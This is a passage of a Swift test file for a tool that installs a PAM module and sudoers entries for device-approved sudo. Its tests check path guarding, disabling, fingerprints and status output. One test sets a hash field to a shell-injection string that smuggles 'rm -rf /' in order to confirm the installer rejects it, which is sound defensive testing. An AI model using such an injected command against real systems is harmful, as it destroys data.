        for setUp in ["writable", "link"] {
            let root = try makeRoot()
            defer { root.remove() }
            let local = root.path + "/usr/local"
            if setUp == "writable" {
                try FileManager.default.createDirectory(atPath: local, withIntermediateDirectories: false, attributes: [.posixPermissions: 0o775])
            } else {
                try FileManager.default.createDirectory(atPath: root.staging + "/elsewhere", withIntermediateDirectories: false)
                try FileManager.default.createSymbolicLink(atPath: local, withDestinationPath: root.staging + "/elsewhere")
            }
            let (status, errors) = try run(try enablePlan(root))
            #expect(status != 0, "\(setUp)")
            #expect(errors.contains(setUp == "writable" ? "others can write" : "symbolic link"), "\(errors)")
            #expect(!FileManager.default.fileExists(atPath: root.paths.module))
            #expect(!FileManager.default.fileExists(atPath: root.staging + "/elsewhere/lib"))
        }
    }

    @Test func refusesUnusableRequirementsAndHashes() throws {
        let root = try makeRoot()
        defer { root.remove() }
        #expect(throws: SudoInstallPlan.PlanError.self) {
            try SudoInstallPlan.enable(
                user: "abby", device: Self.device, peerRequirement: "has\nnewline", module: root.module, state: .init(), paths: root.paths, stamp: "1"
            )
        }
        var badHash = root.module
        badHash.sha256 = "'; rm -rf /; '"
        #expect(throws: SudoInstallPlan.PlanError.self) {
            try SudoInstallPlan.enable(user: "abby", device: Self.device, peerRequirement: Self.peer, module: badHash, state: .init(), paths: root.paths, stamp: "1")
        }
    }

    @Test func disableKeepsWhatOtherUsersNeed() throws {
        let paths = SudoPaths(root: "/tmp/root")
        let content = SudoPAMConfig.adding(to: Self.template)
        let plan = try SudoInstallPlan.disable(user: "abby", state: .init(pamLocal: content, otherUsers: ["sam"]), paths: paths, stamp: "1")
        let script = plan.script()
        #expect(!script.contains(paths.module))
        #expect(!script.contains("sudo_local"))
        #expect(script.contains("/bin/rm -f /tmp/root/etc/stew/sudo-devices/abby"))
        #expect(String(decoding: try #require(plan.files["sudoers"]), as: UTF8.self).contains("Defaults:sam"))
        // disable makes no folders.
        #expect(!script.contains("/bin/mkdir"))
        #expect(throws: SudoInstallPlan.PlanError.self) {
            try SudoInstallPlan.disable(user: "bad user", state: .init(), paths: paths, stamp: "1")
        }
    }

    @Test func fingerprintIsShortAndStable() {
        let key = Data([0x04] + [UInt8](repeating: 1, count: 64))
        let fingerprint = SudoKeyFingerprint.of(x963: key)
        #expect(fingerprint.count == 19)
        #expect(fingerprint.split(separator: " ").count == 4)
        #expect(fingerprint == SudoKeyFingerprint.of(x963: key))
        #expect(fingerprint != SudoKeyFingerprint.of(x963: Data([0x04] + [UInt8](repeating: 2, count: 64))))
    }

    @Test func pathsUnderRoot() {
        #expect(SudoPaths().module == "/usr/local/lib/pam/pam_stew.so")
        #expect(SudoPaths().trustFile(user: "abby") == "/etc/stew/sudo-devices/abby")
        #expect(SudoPaths(root: "/tmp/x/").pamLocal == "/tmp/x/etc/pam.d/sudo_local")
        #expect(SudoPaths().sudoers == "/etc/sudoers.d/zz-stew")
        #expect(SudoPaths().guardedFolders == ["/usr/local", "/usr/local/lib", "/usr/local/lib/pam", "/etc/stew", "/etc/stew/sudo-devices", "/etc/sudoers.d", "/etc/pam.d"])
    }

    @Test func statusSummary() {
        let on = SudoStatus(moduleInstalled: true, moduleCurrent: true, pamLineInstalled: true, trusted: true, sudoersInstalled: true, keyExists: true)
        #expect(on.summary == .on)
        // Without the sudoers file one approval would cover later commands: not on.
        #expect(SudoStatus(moduleInstalled: true, moduleCurrent: true, pamLineInstalled: true, trusted: true, sudoersInstalled: false, keyExists: true).summary == .partly)
        // Trust that names another build of stew needs enable again.
        #expect(SudoStatus(moduleInstalled: true, moduleCurrent: true, pamLineInstalled: true, trusted: true, sudoersInstalled: true, keyExists: true, peerCurrent: false).summary == .outdated)
        let withKey = SudoStatus(moduleInstalled: true, moduleCurrent: true, pamLineInstalled: true, trusted: true, sudoersInstalled: true, keyExists: true, fingerprint: "3f9a 0c41 b7e2 5d18")
        #expect(withKey.lines.contains { $0.contains("(key 3f9a 0c41 b7e2 5d18)") })
        #expect(!withKey.lines.contains(SudoStatus.cannotApproveNote))
        // A build without stew's keychain access group says it cannot approve sudo.
        let source = SudoStatus(moduleInstalled: false, moduleCurrent: nil, pamLineInstalled: false, trusted: false, sudoersInstalled: false, keyExists: false, canApprove: false)
        #expect(source.lines.contains(SudoStatus.cannotApproveNote))
        #expect(source.lines.first == "sudo approval: off.")
        // After the upgrade from a key file: the trust file names a key stew no longer has.
        let lost = SudoStatus(moduleInstalled: true, moduleCurrent: true, pamLineInstalled: true, trusted: false, sudoersInstalled: true, keyExists: false, keyLost: true)
        #expect(lost.summary == .partly)
        #expect(lost.lines.contains(SudoStatus.keyLostNote))
        #expect(SudoStatus(moduleInstalled: false, moduleCurrent: nil, pamLineInstalled: false, trusted: false, sudoersInstalled: false, keyExists: true).summary == .off)
        #expect(SudoStatus(moduleInstalled: true, moduleCurrent: false, pamLineInstalled: true, trusted: true, sudoersInstalled: true, keyExists: true).summary == .outdated)
        #expect(SudoStatus(moduleInstalled: true, moduleCurrent: true, pamLineInstalled: false, trusted: true, sudoersInstalled: true, keyExists: true).summary == .partly)
    }
}
